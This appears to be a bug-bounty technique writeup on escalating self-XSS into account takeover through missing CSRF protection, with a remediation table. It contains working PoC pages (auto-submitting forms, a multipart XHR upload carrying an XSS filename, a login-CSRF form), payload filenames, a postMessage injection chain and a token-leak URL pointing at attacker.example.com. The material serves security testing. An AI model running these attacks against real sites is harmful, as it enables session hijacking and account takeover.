# Self-XSS Escalation via CSRF

Self-XSS = typically informational. When CSRF protection absent from same endpoint (or login endpoint), self-XSS becomes exploitable against arbitrary victims.

Four escalation variants:
1. CSRF on state-changing endpoint → forces victim to submit XSS payload into their own profile
2. CSRF on file upload → forces victim to upload malicious filename, XSS at upload time
3. Login CSRF + self-XSS → forces victim into attacker's session, attacker's self-XSS fires in victim's browser
4. Login CSRF + session-bound nonce bypass + postMessage relay → full ATO via OAuth code capture

## Indicators

- Field reflecting input into JS string context/HTML attribute/filename, but only in submitter's session
- Endpoint has no CSRF token, no `SameSite=Strict`, no `Origin`/`Referer` validation
- Login endpoint accepts cross-origin POST without CSRF token
- CSRF token not rotating between sessions (device-bound)
- postMessage handlers trusting third-party origins

### Detection Checklist

```
1. Find any self-XSS (payload fires only for submitter)
2. Test same endpoint for CSRF:
   - Remove CSRF token → server accepts?
   - Submit with Origin: https://evil.com → server accepts?
3. Test login endpoint for CSRF:
   POST /login HTTP/1.1
   Origin: https://evil.com
   email=attacker@evil.com&password=attacker_password
   → Logs in successfully → Login CSRF confirmed
4. Test CSRF token persistence:
   a. Note token value
   b. Log out
   c. Log in again
   d. Same token → device-bound
5. Any self-XSS + CSRF on same endpoint = escalated finding
```

---

## Variant 1: CSRF on State-Changing Endpoint → Stored XSS

Edit-profile lacks CSRF. Self-XSS in display name (JS string context, single-quote breakout).

**Payload:**
```
Victim'-alert(document.cookie)-'
```

### PoC

```html
<html>
<body onload="document.csrf.submit()">
<form name="csrf" action="https://target.example.com/api/profile" method="POST">
  <input name="display_name" value="x'-alert(document.domain)-'">
</form>
</body>
</html>
```

**Impact:** Self-XSS (info) → persistent stored XSS affecting any victim viewing poisoned profile.

---

## Variant 2: CSRF on File Upload → XSS at Upload Time

Upload endpoint reflects filename in response without HTML sanitization. CSRF missing → attacker forces victim's browser to upload malicious filename.

**Payload filenames:**
```
<img src=x onerror=alert(document.domain)>.csv
"><script>alert(document.domain)</script>.png
{{7*7}}.pdf
```

**Note:** multipart endpoints NOT immune to CSRF — `XMLHttpRequest` with `Blob` sends arbitrary multipart cross-origin.

### PoC (Multipart XHR)

```html
<html>
  <body>
  <script>history.pushState('', '', '/')</script>
    <script>
      var uploadId = TARGET_UPLOAD_ID;
      function submitRequest() {
        var xhr = new XMLHttpRequest();
        xhr.open("POST", `https://target.example.com/users/uploadFile?uploadId=${uploadId}`, true);
        xhr.setRequestHeader("Content-Type", "multipart/form-data; boundary=---------------------------1566359571913");
        xhr.withCredentials = true;
        var body = "-----------------------------1566359571913\r\n" +
          "Content-Disposition: form-data; name=\"uploadedFile\"; " +
          "filename=\"<img src=x onerror=alert(document.domain)>.csv\"\r\n" +
          "Content-Type: text/csv\r\n\r\n" +
          "data\r\n" +
          "-----------------------------1566359571913--\r\n";
        var aBody = new Uint8Array(body.length);
        for (var i = 0; i < aBody.length; i++)
          aBody[i] = body.charCodeAt(i);
        xhr.send(new Blob([aBody]));
      }
    </script>
    <form action="#"><input type="button" value="Submit" onclick="submitRequest();"/></form>
  </body>
</html>
```

**Impact:** Self-XSS on upload (info) → CSRF-triggered XSS → ATO (Critical P1).

---

## Variant 3: Login CSRF → Victim in Attacker's Session

Login endpoint lacks CSRF. Attacker stores self-XSS in their own account. Page auto-POSTs attacker's credentials → victim logged into attacker's account → self-XSS fires in victim's browser on attacker's origin.

### PoC (Credential Login)

```html
<!DOCTYPE html>
<html>
<body onload="document.forms[0].submit()">
<form action="https://target.example.com/login" method="POST">
  <input name="email" value="attacker@evil.com">
  <input name="password" value="attacker_password">
</form>
</body>
</html>
```

### Variant 3b: Login CSRF + Device-Bound CSRF Token → ATO

If CSRF token doesn't rotate between sessions:
1. CSRF-login victim into attacker's account
2. Self-XSS reads victim's device-bound CSRF token (still in browser storage/cookie)
3. Victim re-authenticates to own account
4. Attacker uses stolen token to change victim email (never rotated)

---

## Variant 4: Login CSRF + Session-Bound Nonce Bypass + postMessage Relay

Login CSRF inverts nonce protection — victim in attacker's session → attacker IS authenticated user → attacker's nonce satisfies server-side validation.

### Attack Flow

```
1. Victim visits attacker's page
2. Login CSRF → victim authenticated as attacker on target.example.com
3. Redirect to vulnerable endpoint with attacker's user_id and nonce:
   https://target.example.com/payment/initialize?user_id=ATTACKER_ID&nonce=ATTACKER_NONCE
4. Server validates nonce against attacker's session → passes
5. Server embeds payment-provider.example.com in iframe
6. XSS in payment-provider.example.com sends crafted postMessage to parent
7. Parent injects attacker HTML into DOM without sanitization
8. JS executes in context of target.example.com
9. Escalate: capture OAuth codes, query internal APIs, initiate ATO
```

### Vulnerable postMessage Pattern

```javascript
window.addEventListener('message', function(event) {
  if (event.origin !== 'https://payment-provider.example.com') return;
  if (event.data.type === 'paymentProvider.learnMore') {
    // Unsanitized:
    document.getElementById('info-panel').innerHTML = event.data.content;
  }
});
```

Origin check only validates domain — XSS on trusted domain bypasses it.

### CSRF Token Exfiltration via Path Traversal

```
# If app makes GET /verify/<CODE> with x-csrf-token header:
/?code=../redirect?url=https://attacker.example.com
→ x-csrf-token sent to attacker in request headers
```

---

## Severity Escalation Table

| Bugs Found | Standalone | Combined |
|---|---|---|
| Self-XSS only | Info | Info |
| CSRF on login only | Low | Low |
| CSRF on creation/upload only | Low | Low |
| Self-XSS + CSRF on same endpoint | Info + Low | High (P2) |
| Self-XSS + Login CSRF | Info + Low | High (P2) |
| Self-XSS + CSRF on upload → email change | Info + Low | Critical (P1 ATO) |
| Self-XSS + Login CSRF + persistent CSRF token | Info + Low + Medium | Critical (P1 ATO) |
| Self-XSS + Login CSRF + nonce bypass + postMessage | Info + Low | Critical (P1 ATO) |

## Key Takeaways

- Self-XSS NOT automatically out-of-scope. Immediately pivot to testing CSRF on same endpoint AND login endpoint.
- Login CSRF alone low-impact but unlocks escalation for any self-XSS in app.
- Multipart upload endpoints NOT CSRF-immune — XHR with Blob sends arbitrary multipart cross-origin.
- Device-bound CSRF tokens stolen by cross-account XSS, reused after victim re-authenticates.
- postMessage handlers trusting third-party origins as secure as those third parties — XSS on trusted domain bypasses origin check.
- Two weak findings (self-XSS + CSRF) routinely produce High/Critical neither reaches alone.

### Remediation

| Issue | Fix |
|---|---|
| CSRF on login | Validate `Origin`/`Referer`; add CSRF token to login form |
| CSRF on state-changing endpoints | Standard CSRF token required |
| CSRF on file upload | CSRF token required; reject multipart without valid token |
| Device-bound CSRF tokens | Rotate on every login and session change |
| Self-XSS | Sanitize all user input before reflecting into HTML/JS |
| Unsanitized postMessage | Sanitize or use structured data; don't inject raw message content into innerHTML |
